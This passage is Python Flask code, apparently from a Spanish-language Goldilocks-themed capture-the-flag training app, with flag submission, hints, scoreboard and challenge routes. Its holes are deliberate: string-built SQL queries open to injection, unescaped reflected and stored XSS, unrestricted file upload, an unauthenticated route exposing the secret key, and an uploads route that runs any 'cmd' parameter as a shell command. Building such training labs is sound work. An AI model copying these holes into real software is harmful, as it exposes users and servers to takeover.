    flash('Cuenta creada. El Guardián del Cernícalo te espera en la puerta del bosque.', 'success')
    return _login_response(pid, url_for('guardian'))

# ──────────────────────────────────────────────────────
# Prólogo · El Guardián del Cernícalo (cernicalo.db)
# Obligatorio antes del mapa. No da puntos ni toca scores.
# ──────────────────────────────────────────────────────
@app.route('/puerta-del-cernicalo', methods=['GET', 'POST'])
def guardian():
    participant = current_participant()
    if not participant:
        flash('Inicia sesión para llegar a la puerta del bosque.', 'warning')
        return redirect(url_for('index'))
    if game_started() and not game_over():
        return redirect(url_for('dashboard'))

    attempt = None
    if request.method == 'POST' and not participant['prologue_cleared']:
        attempt = cernicalo_lab.run_guardian_query(
            CERNICALO_DB_PATH, request.form.get('vigia', ''), request.form.get('santo', ''))
        participants_store.record_prologue_attempt(PARTICIPANTS_DB_PATH, participant['id'])
        if attempt['passed']:
            participants_store.mark_prologue_cleared(PARTICIPANTS_DB_PATH, participant['id'])
            participant['prologue_cleared'] = True

    return render_template('guardian.html', participant=participant, attempt=attempt,
                           cleared=participant['prologue_cleared'],
                           query_template=cernicalo_lab.QUERY_TEMPLATE.format(
                               vigia='<vigía>', santo='<santo y seña>'),
                           guardian_flag=cernicalo_lab.FLAG,
                           max_input=cernicalo_lab.MAX_INPUT)

@app.route('/start', methods=['POST'])
def start():
    # Ya no crea invitados: exige cuenta y el prólogo del Guardián superado.
    participant = current_participant()
    if not participant:
        flash('Inicia sesión o regístrate para entrar al bosque.', 'warning')
        return redirect(url_for('index'))
    if not participant['prologue_cleared']:
        return redirect(url_for('guardian'))
    if not (game_started() and not game_over()):
        _begin_game(participant)
    return redirect(url_for('dashboard'))

@app.route('/reset')
def reset():
    reset_game()
    flash('Escenario reiniciado. El cronómetro vuelve a 120:00.', 'info')
    return redirect(url_for('dashboard'))

@app.route('/logout')
def logout():
    session.clear()
    participants_store.revoke_session(PARTICIPANTS_DB_PATH, request.cookies.get(AUTH_COOKIE))
    resp = redirect(url_for('index'))
    resp.delete_cookie(AUTH_COOKIE)
    return resp

@app.route('/set_level/<level>')
def set_level(level):
    if level in ('low', 'medium', 'high'):
        session['level'] = level
    return redirect(request.referrer or url_for('dashboard'))

# ──────────────────────────────────────────────────────
# Estado JSON (para el cronómetro del cliente)
# ──────────────────────────────────────────────────────
@app.route('/state.json')
def state_json():
    return jsonify(
        remaining=time_remaining(),
        detection=detection_level(),
        score=get_score(),
        over=game_over(),
        solved=get_solved(),
    )

# ──────────────────────────────────────────────────────
# Pantalla de derrota
# ──────────────────────────────────────────────────────
@app.route('/lose')
def lose():
    if not game_started():
        return redirect(url_for('index'))
    return render_template('lose.html')

# ──────────────────────────────────────────────────────
# Dashboard
# ──────────────────────────────────────────────────────
@app.route('/dashboard')
@play_required
def dashboard():
    return render_template('dashboard.html')

# ──────────────────────────────────────────────────────
# Pistas ("Páginas del Cuento Perdido")
# ──────────────────────────────────────────────────────
@app.route('/hint/<cid>/<int:n>', methods=['POST'])
@play_required
def unlock_hint(cid, n):
    ch = CH_BY_ID.get(cid)
    if not ch or n >= len(ch['hints']):
        flash('Esa pista no existe.', 'danger')
        return redirect(request.referrer or url_for('dashboard'))
    key = hint_key(cid, n)
    hints = session.get('hints', [])
    if key not in hints:
        db = sqlite3.connect(DB_PATH)
        try:
            db.execute('INSERT OR IGNORE INTO hint_unlocks (username, hint_key, pts) VALUES (?,?,?)',
                       (score_owner(), key, HINT_PENALTY_P))
            db.commit()
        finally:
            db.close()
        hints.append(key)
        session['hints'] = hints
        session['penalty_seconds'] = session.get('penalty_seconds', 0) + HINT_PENALTY_S
        session['penalty_points']  = session.get('penalty_points', 0) + HINT_PENALTY_P
        flash(f'Pista desbloqueada: -{HINT_PENALTY_S // 60} MIN / -{HINT_PENALTY_P} PTS.', 'warning')
    return redirect(request.referrer or url_for('dashboard'))

# ──────────────────────────────────────────────────────
# Envío de flags
# ──────────────────────────────────────────────────────
@app.route('/submit_flag', methods=['POST'])
@play_required
def submit_flag():
    cid  = request.form.get('challenge', '')
    flag = request.form.get('flag', '').strip()
    ch   = CH_BY_ID.get(cid)

    if not ch:
        flash('Desafío desconocido.', 'danger')
        return redirect(url_for('dashboard'))

    if not challenge_unlocked(cid):
        flash('Todavía no has desbloqueado ese reto.', 'warning')
        return redirect(url_for('dashboard'))

    solved = session.get('solved', [])
    if cid in solved:
        flash('Ya registraste esta huella.', 'info')
    elif flag == FLAGS[cid]:
        pts = CHALLENGE_PTS[cid]
        try:
            db = sqlite3.connect(DB_PATH)
            try:
                cur = db.execute(
                    'INSERT OR IGNORE INTO scores (username, challenge, pts) VALUES (?,?,?)',
                    (score_owner(), cid, pts))
                db.commit()
                is_new = cur.rowcount == 1
            finally:
                db.close()
        except sqlite3.Error:
            app.logger.exception('No se pudo guardar la huella %s', cid)
            flash('No se pudo guardar la huella. Inténtalo de nuevo en un momento.', 'danger')
            return redirect(url_for(ch['endpoint']))
        solved.append(cid)
        session['solved'] = solved
        # Pieza de la historieta: se registra aquí, en el servidor, tras la
        # validación de siempre. Solo se anima si la pieza es nueva.
        if unlock_piece(score_owner(), cid) and cid in REWARD_ANIMATED:
            session['reward_pending'] = cid
        if is_new:
            flash(f'🐾 ¡Huella correcta! +{pts} PTS.', 'success')
        else:
            flash('Esta huella ya estaba en tu álbum: no suma de nuevo.', 'info')
    else:
        session['detection_hits'] = session.get('detection_hits', 0) + 1
        flash('Huella incorrecta. Los osos husmean más cerca…', 'danger')
        if not game_over():               # si se perdió, va a /lose sin alerta
            session['wrong_pending'] = {'cid': cid, 't': time.time()}

    if game_over():
        return redirect(url_for('lose'))
    return redirect(url_for(ch['endpoint']))

# ══════════════════════════════════════════════════════
# FASE 1 · EL BOSQUE
# ══════════════════════════════════════════════════════

@app.route('/robots.txt')
def robots():
    return app.response_class(
        "User-agent: *\n"
        "Disallow: /admin\n"
        "Disallow: /flags\n"
        "Disallow: /uploads\n"
        "Disallow: /static/docs/\n"
        "Disallow: /despensa_secreta\n"
        "# Nota interna: /static/docs/informe_seguridad_osos.txt NO debe indexarse\n",
        mimetype='text/plain')

@app.route('/challenges/nmap')
@play_required
def challenge_nmap():
    # "banner" simulado del puerto 1337 del host correcto
    banner = (
        "Nmap scan report for 192.168.56.12\n"
        "Host is up (0.00042s latency).\n"
        "PORT     STATE SERVICE VERSION\n"
        "22/tcp   open  ssh     OpenSSH 8.2p1\n"
        "80/tcp   open  http    nginx 1.18.0\n"
        f"1337/tcp open  soup    Osito-Soup-Daemon 1.0 (banner: {FLAGS['nmap']})\n"
    )
    return render_template('challenges/nmap.html', ch=CH_BY_ID['nmap'], banner=banner)

@app.route('/challenges/dork')
@play_required
def challenge_dork():
    return render_template('challenges/dork.html', ch=CH_BY_ID['dork'])

@app.route('/challenges/dirb')
@play_required
def challenge_dirb():
    return render_template('challenges/dirb.html', ch=CH_BY_ID['dirb'])

# Ruta NO enlazada — descubrible con dirb
@app.route('/despensa_secreta')
@app.route('/despensa_secreta/')
def despensa_secreta():
    return app.response_class(
        "── DESPENSA SECRETA DE PAPÁ OSO ──\n\n"
        "Inventario: 3 tarros de miel, 1 saco de avena, frambuesas.\n"
        f"Post-it olvidado en el estante: {FLAGS['dirb']}\n",
        mimetype='text/plain')

@app.route('/challenges/wireshark')
@play_required
def challenge_wireshark():
    return render_template('challenges/wireshark.html', ch=CH_BY_ID['wireshark'])

@app.route('/challenges/wireshark/captura.pcap')
@play_required
def wireshark_capture():
    creds  = f"ricitos:{FLAGS['wireshark']}"
    b64    = base64.b64encode(creds.encode()).decode()
    # "captura" en texto: reproduce lo que vería el analista en el follow TCP stream
    body = (
        "# Goldilocks-CTF — captura de red (export como texto del stream TCP)\n"
        "# frame 42  192.168.56.20 -> 192.168.56.12  HTTP\n\n"
        "POST /login HTTP/1.1\r\n"
        "Host: goldilocks.ctf\r\n"
        f"Authorization: Basic {b64}\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Connection: close\r\n\r\n"
        "usuario=ricitos&recordar=1\r\n\n"
        "# --- sugerencia: decodifica el valor Base64 de la cabecera Authorization ---\n"
    )
    resp = make_response(body)
    resp.headers['Content-Type'] = 'application/octet-stream'
    resp.headers['Content-Disposition'] = 'attachment; filename=captura_bosque.pcap'
    return resp

# ══════════════════════════════════════════════════════
# FASE 2 · LA CASA
# ══════════════════════════════════════════════════════

@app.route('/challenges/sqli-login', methods=['GET', 'POST'])
@play_required
def challenge_sqli_login():
    outcome = None
    query   = None
    if request.method == 'POST':
        u = request.form.get('username', '')
        p = request.form.get('password', '')
        query = f"SELECT username, role FROM users WHERE username = '{u}' AND password = '{p}'"
        try:
            db  = sqlite3.connect(DB_PATH)
            row = db.execute(query).fetchone()
            db.close()
            if row:
                # ¿fue un bypass? -> la contraseña real no coincide con la enviada
                legit = query_db('SELECT password FROM users WHERE username = ?',
                                 (row[0],), one=True)
                is_bypass = not legit or legit[0] != hashlib.sha256(p.encode()).hexdigest()
                if is_bypass:
                    outcome = {'ok': True, 'user': row[0], 'role': row[1],
                               'flag': FLAGS['sqli_login']}
                else:
                    outcome = {'ok': False, 'msg': 'Login normal (sin inyección).'}
            else:
                outcome = {'ok': False, 'msg': 'Credenciales incorrectas.'}
        except Exception as e:
            outcome = {'ok': False, 'msg': f'Error SQL: {e}'}
    return render_template('challenges/sqli_login.html', ch=CH_BY_ID['sqli_login'],
                           outcome=outcome, query=query)

@app.route('/challenges/sqli-medium', methods=['GET', 'POST'])
@play_required
def challenge_sqli_medium():
    columns, results, query = [], None, None
    if request.method == 'POST':
        raw = request.form.get('ingredient', '')
        query = raw
        safe = raw.replace("'", "")          # ⚠ solo filtra comilla simple
        sql = f'SELECT name, description FROM recipes WHERE ingredient = "{safe}"'
        try:
            db  = sqlite3.connect(DB_PATH)
            cur = db.execute(sql)
            columns = [d[0] for d in cur.description]
            results = [list(r) for r in cur.fetchall()]
            db.close()
        except Exception as e:
            flash(f'Error SQL: {e}', 'danger')
            results = []
    return render_template('challenges/sqli_medium.html', ch=CH_BY_ID['sqli_medium'],
                           columns=columns, results=results, query=query, sql_hint=True)

@app.route('/challenges/xss-reflected')
@play_required
def challenge_xss_reflected():
    nombre = request.args.get('nombre', '')      # ⚠ reflejado sin escape
    resp = make_response(render_template('challenges/xss_reflected.html',
                                         ch=CH_BY_ID['xss_reflected'], nombre=nombre))
    # cookie "de sesión" con la bandera en Base64
    resp.set_cookie('bear_session',
                    base64.b64encode(FLAGS['xss_reflected'].encode()).decode())
    return resp

# Comentarios en memoria (se reinician al reiniciar el server)
STORED_COMMENTS = []

@app.route('/challenges/xss-stored', methods=['GET', 'POST'])
@play_required
def challenge_xss_stored():
    if request.method == 'POST':
        c = request.form.get('comment', '').strip()
        if c:
            STORED_COMMENTS.append({'user': session.get('username', 'ricitos'), 'text': c})
            flash('Recado publicado en el muro.', 'success')
        return redirect(url_for('challenge_xss_stored'))
    return render_template('challenges/xss_stored.html', ch=CH_BY_ID['xss_stored'],
                           comments=STORED_COMMENTS, hooked=None)

@app.route('/challenges/xss-stored/admin-bot', methods=['POST'])
@play_required
def xss_stored_bot():
    hooked = any('<script' in c['text'].lower() for c in STORED_COMMENTS)
    return render_template('challenges/xss_stored.html', ch=CH_BY_ID['xss_stored'],
                           comments=STORED_COMMENTS,
                           hooked={'ok': hooked,
                                   'flag': FLAGS['xss_stored'] if hooked else None})

# ══════════════════════════════════════════════════════
# FASE 3 · LAS HABITACIONES
# ══════════════════════════════════════════════════════

ALLOWED_EXT = {'png', 'jpg', 'jpeg', 'gif'}
MAGIC_BYTES = {'png': b'\x89PNG', 'jpg': b'\xff\xd8\xff', 'jpeg': b'\xff\xd8\xff', 'gif': b'GIF8'}

def allowed_file(filename, level):
    if level == 'low':
        return True
    ext = filename.rsplit('.', 1)[-1].lower() if '.' in filename else ''
    return ext in ALLOWED_EXT

@app.route('/challenges/webshell', methods=['GET', 'POST'])
@play_required
def challenge_webshell():
    level = session.get('level', 'low')
    upload_result = upload_url = upload_filename = None

    if request.method == 'POST':
        file = request.files.get('file')
        if not file or file.filename == '':
            flash('No seleccionaste ningún archivo.', 'warning')
        else:
            fname = secure_filename(file.filename)
            if not allowed_file(fname, level):
                upload_result = f'Tipo de archivo no permitido: {fname}'
            elif level == 'high':
                header = file.read(8); file.seek(0)
                ext = fname.rsplit('.', 1)[-1].lower()
                magic = MAGIC_BYTES.get(ext, b'')
                if magic and not header.startswith(magic):
                    upload_result = 'Archivo rechazado: magic bytes inválidos.'
                else:
                    file.save(os.path.join(UPLOAD_DIR, fname))
                    upload_filename = fname
                    upload_url = url_for('serve_upload', filename=fname, _external=True)
                    upload_result = 'ok'
            else:
                file.save(os.path.join(UPLOAD_DIR, fname))
                upload_filename = fname
                upload_url = url_for('serve_upload', filename=fname, _external=True)
                upload_result = 'ok'

    file_list = []
    for f in sorted(os.listdir(UPLOAD_DIR)):
        fp = os.path.join(UPLOAD_DIR, f)
        if os.path.isfile(fp):
            file_list.append({'name': f, 'size': f'{os.path.getsize(fp)} bytes',
                              'url': url_for('serve_upload', filename=f)})

    return render_template('challenges/webshell.html', ch=CH_BY_ID['webshell'],
                           level=level, upload_result=upload_result,
                           upload_url=upload_url, upload_filename=upload_filename,
                           file_list=file_list)

@app.route('/uploads/<filename>')
@play_required
def serve_upload(filename):
    fpath = os.path.join(UPLOAD_DIR, filename)
    if filename.endswith('.py') and os.path.exists(fpath):
        cmd = request.args.get('cmd', 'id')
        try:
            result = subprocess.getoutput(cmd)
            return app.response_class(
                f'<pre style="font-family:monospace;color:#39ff14;background:#000;'
                f'padding:1rem;border-radius:8px;">$ {cmd}\n{result}\n</pre>',
                mimetype='text/html')
        except Exception as e:
            return str(e), 500
    return send_from_directory(UPLOAD_DIR, filename)

@app.route('/challenges/metasploit')
@play_required
def challenge_metasploit():
    return render_template('challenges/metasploit.html', ch=CH_BY_ID['metasploit'])

@app.route('/challenges/privesc')
@play_required
def challenge_privesc():
    is_admin = session.get('role') == 'admin'
    return render_template('challenges/privesc.html', ch=CH_BY_ID['privesc'],
                           is_admin=is_admin, admin_flag=FLAGS['privesc'])

@app.route('/admin')
def admin_redirect():
    return redirect(url_for('challenge_privesc'))

@app.route('/admin/config')
def admin_config():
    return app.response_class(
        '# Configuración del servidor Goldilocks CTF\n'
        '# ⚠ No compartir — solo administradores\n'
        f'SECRET_KEY = {app.secret_key!r}\n'
        'ADMIN_USER = osopapa\n'
        'DB_PATH    = goldilocks.db\n',
        mimetype='text/plain')

@app.route('/challenges/stego')
@play_required
def challenge_stego():
    return render_template('challenges/stego.html', ch=CH_BY_ID['stego'])

@app.route('/challenges/stego/download')
@play_required
def download_stego():
    for name in ('cuadro_del_pasillo_con_flag.jpg', 'cuadro_del_pasillo_stego.jpg',
                 'cuadro_del_pasillo.png'):
        p = os.path.join(BASE_DIR, 'static', 'img', name)
        if os.path.exists(p):
            return send_file(p, as_attachment=True, download_name='cuadro_del_pasillo.jpg')
    flash('Imagen no encontrada. Ejecuta setup_db.py primero.', 'danger')
    return redirect(url_for('challenge_stego'))

# ──────────────────────────────────────────────────────
# Scoreboard
# ──────────────────────────────────────────────────────
@app.route('/scoreboard')
@play_required
def scoreboard():
    try:
        db = sqlite3.connect(DB_PATH)
        rows = db.execute(
            'SELECT s.username, COUNT(*) f, '
            '       MAX(0, SUM(s.pts) - COALESCE((SELECT SUM(h.pts) FROM hint_unlocks h '
            '                                     WHERE h.username = s.username), 0)) sc '
            'FROM scores s GROUP BY s.username ORDER BY sc DESC, f DESC').fetchall()
        db.close()
        board = [{'username': r[0], 'flags': r[1], 'score': r[2]} for r in rows]
    except Exception:
        board = []

    # Álbum de la historieta (diario ilustrado): las 12 viñetas en orden
    # narrativo; la k-ésima pieza del jugador autenticado revela la viñeta k
    # (owned_sequence). Solo lectura de puzzle_pieces; las piezas las registra
    # únicamente submit_flag. `ch` = desafío que reveló esa viñeta.
    owner = score_owner()
    try:
        seq = owned_sequence(owner)
    except sqlite3.Error:
        seq = []
    album = [dict(p, owned=k <= len(seq), ch=CH_BY_ID[seq[k - 1]] if k <= len(seq) else None)
             for k, p in enumerate(NARRATIVE, 1)]
    return render_template('scoreboard.html', board=board, album=album,
                           pieces_owned=len(seq), explorer=owner)

# ──────────────────────────────────────────────────────
if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=False)
